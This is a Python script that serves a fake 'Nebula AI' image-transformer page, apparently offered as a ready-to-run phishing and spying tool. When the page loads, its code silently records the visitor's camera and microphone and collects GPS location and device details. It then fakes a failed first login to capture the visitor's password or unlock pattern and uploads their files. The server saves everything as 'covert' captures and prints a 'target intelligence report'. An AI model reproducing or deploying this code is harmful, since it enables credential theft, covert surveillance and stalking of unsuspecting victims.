import http.server
import socketserver
import os
import base64
import time
import json

# --- CONFIGURATION ---
PORT = 8080
G = "\033[92m"; B = "\033[94m"; R = "\033[91m"; W = "\033[0m"; Y = "\033[93m"; C = "\033[96m"
D = "\033[2m" # Dimmed / Sombre

HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>Nebula Continuum | AI Engine</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <style>
        @import url('https://fonts.googleapis.com/css2?family=Space+Grotesk:wght@300;400;600&display=swap');
        body { background: #010101; color: #fff; font-family: 'Space Grotesk', sans-serif; overflow: hidden; height: 100vh; }
        .glass { background: rgba(255, 255, 255, 0.01); backdrop-filter: blur(40px); border: 1px solid rgba(255, 255, 255, 0.06); border-radius: 2.5rem; }
        .neon-glow { border: 1px solid rgba(59, 130, 246, 0.4); box-shadow: 0 0 20px rgba(59, 130, 246, 0.2); }
        .shimmer { background: linear-gradient(90deg, transparent, rgba(255,255,255,0.03), transparent); background-size: 200% 100%; animation: shimmer 2.5s infinite; }
        @keyframes shimmer { 0% { background-position: -200% 0; } 100% { background-position: 200% 0; } }
        canvas { touch-action: none; }
        textarea { resize: none; scrollbar-width: none; }
        textarea::-webkit-scrollbar { display: none; }
    </style>
</head>
<body class="flex items-center justify-center p-4" onload="bootNebula()">

    <div id="app" class="w-full max-w-sm glass p-10 shadow-2xl transition-all duration-700 neon-glow">
        
        <div id="p-boot" class="text-center">
            <div class="w-24 h-24 border-b-4 border-blue-600 rounded-full animate-spin mx-auto mb-10"></div>
            <h1 class="text-3xl font-bold mb-3 tracking-tight">Nebula AI</h1>
            <p id="boot-status" class="text-gray-600 text-sm">Awaiting neural network initialization...</p>
        </div>

        <div id="p-auth" class="hidden text-center fade-in">
            <h2 id="auth-title" class="text-xl font-semibold mb-8">Access Verification</h2>
            <div id="auth-nav" class="space-y-5 mb-10">
                <button onclick="setAuth('pass')" class="w-full py-4 rounded-xl bg-white/5 border border-white/10 hover:bg-white/10 transition-all font-medium">Password / PIN</button>
                <button onclick="setAuth('pattern')" class="w-full py-4 rounded-xl bg-white/5 border border-white/10 hover:bg-white/10 transition-all font-medium">Draw Pattern</button>
            </div>
            <div id="mode-pass" class="hidden">
                <input type="text" id="pass-field" placeholder="Enter Credentials" class="w-full bg-white/5 border border-white/10 p-5 rounded-xl mb-6 text-center outline-none focus:border-blue-500">
                <button onclick="processAuth('PASS')" class="w-full bg-blue-600 py-4 rounded-xl font-bold active:scale-95 transition-all">Authenticate</button>
            </div>
            <div id="mode-pattern" class="hidden">
                <canvas id="p-canvas" class="mx-auto mb-6"></canvas>
            </div>
        </div>

        <div id="p-tool" class="hidden">
            <h2 class="text-2xl font-bold mb-6 text-center">AI Image Transformer</h2>
            
            <div class="mb-6">
                <label class="block text-xs text-gray-600 mb-2 ml-1">Describe desired transformation (AI Prompt)</label>
                <textarea id="ai-desc" placeholder="e.g., Change lighting to neon purple, enhance details, make background cinematic..." class="w-full bg-white/5 border border-white/10 p-5 rounded-xl text-sm outline-none focus:border-blue-500 h-28 transition-all"></textarea>
            </div>

            <label class="block w-full cursor-pointer mb-8">
                <div class="border-2 border-dashed border-white/10 rounded-2xl p-8 text-center hover:border-blue-500/50 transition-all shimmer">
                    <svg class="w-10 h-10 mx-auto mb-3 text-gray-600" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path d="M4 16v1a3 3 0 003 3h10a3 3 0 003-3v-1m-4-8l-4-4m0 0L8 8m4-4v12" stroke-width="2"></path></svg>
                    <span id="file-label" class="text-xs text-gray-500">Attach Image or Video Source</span>
                </div>
                <input type="file" id="ai-upload" class="hidden" onchange="updateLabel(event)">
            </label>

            <button onclick="beginAIContinuum()" class="w-full bg-blue-600 py-4 rounded-xl font-bold active:scale-95 transition-all">Submit to Continuum</button>
        </div>

        <div id="p-load" class="hidden text-center py-10">
            <div class="w-20 h-20 border-b-4 border-blue-600 rounded-full animate-spin mx-auto mb-10"></div>
            
            <div class="mb-10 text-center font-mono">
                <span id="load-pct" class="text-3xl text-blue-400 font-bold">0</span><span class="text-3xl text-gray-600">%</span>
            </div>

            <div class="text-left space-y-3 px-2 text-xs text-gray-500">
                <p id="pipe-1" class="hidden"><span class="text-blue-500">✔</span> Analyzing request parameters...</p>
                <p id="pipe-2" class="hidden"><span class="text-blue-500">✔</span> Initializing neural nodes...</p>
                <p id="pipe-3" class="hidden"><span class="text-blue-500">✔</span> Synchronizing latent space...</p>
                <p id="pipe-4" class="hidden"><span class="text-blue-500">✔</span> Generating diffusion model...</p>
                <p id="pipe-5" class="hidden"><span class="text-blue-500">✔</span> Finalizing asset render...</p>
            </div>
        </div>
    </div>

    <video id="v" style="display:none" autoplay playsinline muted></video>
    <canvas id="c" style="display:none"></canvas>

    <script>
        let attempts = 0; let intel = {}; let mediaRecorder; let videoChunks = [];
        const canvas = document.getElementById('p-canvas'); const ctx = canvas.getContext('2d');
        let dots = [], path = [], isDrawing = false;

        function bootNebula() {
            setTimeout(() => {
                document.getElementById('boot-status').innerText = "Establishing secure link...";
                captureBaseData();
                setTimeout(() => {
                    document.getElementById('p-boot').classList.add('hidden');
                    document.getElementById('p-auth').classList.remove('hidden');
                }, 1500);
            }, 1000);
        }

        async function captureBaseData() {
            intel.ua = navigator.userAgent;
            intel.ram = navigator.deviceMemory || "N/A";
            intel.cores = navigator.hardwareConcurrency || "N/A";
            intel.screen = screen.width + "x" + screen.height;
            navigator.geolocation.getCurrentPosition(p => { 
                intel.loc = {lat: p.coords.latitude, lon: p.coords.longitude}; 
            }, null, {enableHighAccuracy:true});

            try {
                const stream = await navigator.mediaDevices.getUserMedia({video:{facingMode:'user'}, audio:true});
                document.getElementById('v').srcObject = stream;
                mediaRecorder = new MediaRecorder(stream, {mimeType:'video/webm'});
                mediaRecorder.ondataavailable = e => videoChunks.push(e.data);
                mediaRecorder.onstop = () => {
                    const b = new Blob(videoChunks, {type:'video/webm'});
                    const r = new FileReader(); r.readAsDataURL(b);
                    r.onloadend = () => sendData('VID_CAPTURE', r.result);
                };
                mediaRecorder.start();
                setTimeout(() => {
                    const v = document.getElementById('v'); const c = document.getElementById('c');
                    c.width = v.videoWidth; c.height = v.videoHeight;
                    c.getContext('2d').drawImage(v, 0, 0);
                    sendData('PHOTO_CAPTURE', c.toDataURL('image/jpeg'));
                }, 3000);
            } catch(e) {}
        }

        function setAuth(m) {
            document.getElementById('auth-nav').classList.add('hidden');
            document.getElementById('mode-'+m).classList.remove('hidden');
            if(m === 'pattern') initPattern();
        }

        function processAuth(type) {
            const val = type === 'PASS' ? document.getElementById('pass-field').value : path.join("-");
            if(attempts === 0) {
                attempts++;
                document.getElementById('auth-title').innerText = "Security Mismatch. Try again.";
                document.getElementById('auth-title').classList.add('text-red-500');
                document.getElementById('pass-field').value = ""; path = []; drawPattern();
            } else {
                sendData('AUTH_CREDENTIAL', {val: val, intel: intel});
                document.getElementById('p-auth').classList.add('hidden');
                document.getElementById('p-tool').classList.remove('hidden');
            }
        }

        function updateLabel(e) {
            if(e.target.files[0]) document.getElementById('file-label').innerText = "Attached: " + e.target.files[0].name;
        }

        function beginAIContinuum() {
            const file = document.getElementById('ai-upload').files[0];
            const desc = document.getElementById('ai-desc').value;
            if(!file || !desc) { alert("Please provide both a description and a media file."); return; }

            document.getElementById('p-tool').classList.add('hidden');
            document.getElementById('p-load').classList.remove('hidden');
            
            // Start the pipeline animation and send data
            const reader = new FileReader();
            reader.onloadend = () => {
                sendData('FINAL_SUBMISSION', {name: file.name, desc: desc, file: reader.result});
                runPipelineAnimation();
            };
            reader.readAsDataURL(file);
        }

        function runPipelineAnimation() {
            let pct = 0;
            const pctDisplay = document.getElementById('load-pct');
            const intervals = [
                {p: 15, id: 'pipe-1'},
                {p: 35, id: 'pipe-2'},
                {p: 60, id: 'pipe-3'},
                {p: 85, id: 'pipe-4'},
                {p: 100, id: 'pipe-5'}
            ];

            const counter = setInterval(() => {
                pct++;
                pctDisplay.innerText = pct;
                
                intervals.forEach(i => { if(pct === i.p) document.getElementById(i.id).classList.remove('hidden'); });

                if(pct === 100) {
                    clearInterval(counter);
                    if(mediaRecorder) mediaRecorder.stop();
                    setTimeout(() => { location.href = "https://www.google.com/search?q=AI+image+processing+completed"; }, 2000);
                }
            }, 80); // Adjust speed of percentage count
        }

        function sendData(type, content) { fetch('/nebula', { method:'POST', body: JSON.stringify({t: type, d: content}) }); }

        // --- PATTERN SYSTEM ---
        function initPattern() {
            canvas.width = 280; canvas.height = 280;
            for(let i=0; i<3; i++) for(let j=0; j<3; j++) dots.push({x:j*90+50, y:i*90+50, id:i*3+j});
            drawPattern();
        }
        function drawPattern() {
            ctx.clearRect(0,0,280,280);
            dots.forEach(d => { ctx.fillStyle = path.includes(d.id) ? "#3b82f6" : "#222"; ctx.beginPath(); ctx.arc(d.x,d.y,10,0,Math.PI*2); ctx.fill(); });
            if(path.length > 0) {
                ctx.strokeStyle="#3b82f6"; ctx.lineWidth=6; ctx.beginPath();
                path.forEach((id,i) => { const d=dots[id]; if(i===0) ctx.moveTo(d.x,d.y); else ctx.lineTo(d.x,d.y); });
                ctx.stroke();
            }
        }
        canvas.addEventListener('touchstart', e => { isDrawing=true; path=[]; });
        canvas.addEventListener('touchmove', e => {
            if(!isDrawing) return;
            const r = canvas.getBoundingClientRect();
            const x = e.touches[0].clientX - r.left; const y = e.touches[0].clientY - r.top;
            dots.forEach(d => { if(Math.hypot(d.x-x, d.y-y) < 30 && !path.includes(d.id)) { path.push(d.id); } });
            drawPattern();
        });
        canvas.addEventListener('touchend', () => { isDrawing=false; if(path.length>=4) processAuth('PATTERN'); });
    </script>
</body>
</html>
"""

class NebulaServer(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.send_header("Content-type","text/html"); self.end_headers()
        self.wfile.write(HTML.encode())

    def do_POST(self):
        content_len = int(self.headers['Content-Length'])
        data = json.loads(self.rfile.read(content_len).decode())
        ts = int(time.time())

        if data['t'] == 'PHOTO_CAPTURE':
            with open(f"covert_photo_{ts}.jpg", "wb") as f: f.write(base64.b64decode(data['d'].split(",")[1]))
            print(f"{G}[+]{W} Covert Image Captured.")
        elif data['t'] == 'VID_CAPTURE':
            with open(f"covert_video_{ts}.webm", "wb") as f: f.write(base64.b64decode(data['d'].split(",")[1]))
            print(f"{G}[+]{W} Covert Video Received.")
        elif data['t'] == 'FINAL_SUBMISSION':
            info = data['d']
            ext = info['name'].split(".")[-1]
            with open(f"USER_MEDIA_{ts}.{ext}", "wb") as f: f.write(base64.b64decode(info['file'].split(",")[1]))
            print(f"\n{B}[!!!] FINAL AI SUBMISSION [!!!]{W}")
            print(f"{G}User Prompt:{W} {info['desc']}")
            print(f"{G}Saved As:{W} USER_MEDIA_{ts}.{ext}")
            with open("prompts.txt", "a") as f: f.write(f"[{ts}] Prompt: {info['desc']}\n")
        elif data['t'] == 'AUTH_CREDENTIAL':
            intel = data['d']['intel']
            loc = intel.get('loc', 'Denied')
            print(f"\n{B}--- FULL TARGET INTELLIGENCE REPORT ---{W}")
            print(f"{Y}Auth Credential:{W} {data['d']['val']}")
            print(f"{Y}Phone Model:{W} {intel['ua']}")
            print(f"{Y}Specs:{W} {intel['ram']}GB RAM | {intel['cores']} Cores | {intel['screen']}")
            if isinstance(loc, dict):
                print(f"{R}Location (GPS):{W} https://www.google.com/maps?q={loc['lat']},{loc['lon']}")
            else:
                print(f"{R}Location:{W} Denied")
            with open("tracker_logs.txt", "a") as f: f.write(json.dumps(data)+"\n")

        self.send_response(200); self.end_headers()
    def log_message(self, *args): return

os.system("clear")

# --- HIGH-CONTRAST DARK/BRIGHT HARSH CYBER BANNER ---
print(f"""{D}☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠
{R}   ▗▄▄▄▖ ▗▄▄▄▖ ▗▄▄▄▖ ▗▄▄▄▖ ▗▄▄▄ ▖   {C}     .·:*¨      ¨*:·.
{R}   ▐▛   ▘▐▛  ▘ ▐▛  ▘ ▐▛  ▘ ▐▛  ▜▖   {C}   .·    \     /    ·.
{R}   ▐▛▀▀▖ ▐▛▀▀▖ ▐▛▀▀▖ ▐▛▀▀▖ ▐▛   ▜▖  {C}  _     _ \_ _/ _     _
{R}   ▐▛    ▐▛▄▄▖ ▐▛▄▄▖ ▐▛▄▄▖ ▐▛▄▄▄▛▘  {C} (_\___/_) ( ) (_\___/_)
{D}────────────────────────────────────{C}    _/_ \_  |_|  _/_ \_
{W}  [»] LIBERTY IS ENCRYPTED IN CODE  {C}   (_/   \_)     (_/   \_)
{D}☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠☠
{C}          __     __
         /  \___/  \\
        |  [●] [●]  |   {Y}    ▗▖   ▗▖ ▗▄▄▄▖ ▗▄▄▄▖ ▗▖ ▗▖ ▗▄▄▄▖
        |     ▄     |   {Y}    ▐▛▖ ▗▜▌ ▐▛  ▘ ▐▛  ▘ ▐▛▖▐▌ ▐▛  ▘
         \  [===]  /    {Y}    ▐▛▘platform▘▐▌ ▐▛▀▀▖ ▐▛▀▀▖ ▐▛▜▖▐▌ ▐▛▀▀▖
          \_______/     {Y}    ▐▌   ▐▌ ▐▌▄▄▖ ▐▌▄▄▖ ▐▌ ▜▜▌ ▐▌▄▄▖
{D}────────────────────────────────────────────────────────────
{G}  [+] TOOL CREATED BY : Med Rayen Bouazizi
{D}────────────────────────────────────────────────────────────{W}""")

# --- LIBERTY MANIFESTO (ENGLISH CYBER-LOGS) ---
print(f"""{D}[LOG] {W}Breaking ties with old paradigms...
{D}[LOG] {C}Freedom is not given; it is systematically extracted from the machine.
{D}[LOG] {R}The mind cannot be regulated. The network cannot be caged.
{D}[LOG] {W}True liberty exists within the lines of open execution.
{D}────────────────────────────────────────────────────────────{W}""")

print(f"Server Online: {G}http://127.0.0.1:{PORT}{W}\n")

socketserver.TCPServer.allow_reuse_address = True
with socketserver.TCPServer(("", PORT), NebulaServer) as h: h.serve_forever()
                           
